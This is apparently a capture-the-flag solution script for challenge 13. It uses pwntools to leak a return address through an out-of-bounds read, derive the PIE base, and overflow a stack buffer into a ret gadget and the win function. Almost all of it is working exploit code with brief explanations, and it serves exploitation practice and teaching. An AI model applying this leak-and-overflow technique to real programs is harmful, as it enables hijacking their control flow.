"""13 PIE leak: items[5] is the saved return address (into main). Subtract its known offset to get the PIE
base, then overflow with ret + win at their real addresses."""
import re
import subprocess
from common import chall, start, step, show, done, find_flag, protections
from pwn import p64, ROP

elf, path, _ = chall("13")
show("protections", protections(elf))
asm = subprocess.run(["objdump", "-d", "--no-show-raw-insn", path], capture_output=True, text=True).stdout
ret_site = int(re.search(r"call +\w+ <vuln>\n +([0-9a-f]+):", asm).group(1), 16)
show("return site in main (offset)", hex(ret_site))
step("items[] is at rbp-0x20, the return address at rbp+8: index (0x20 + 8) / 8 = 5")
_, io = start("13")
io.sendlineafter(b"item? ", b"5")
leak = int(io.recvline().split(b"= ")[1], 16)
elf.address = leak - ret_site
show("leaked", hex(leak))
show("PIE base", hex(elf.address))
ret = ROP(elf).find_gadget(["ret"])[0]
step("buf at rbp-0x40: 0x48 bytes to the return address; ret keeps the stack 16-byte aligned for printf")
io.sendlineafter(b"Comment: ", b"A" * 0x48 + p64(ret) + p64(elf.symbols["win"]))
out = io.recvall(timeout=3)
show("output", out)
done(find_flag(out))
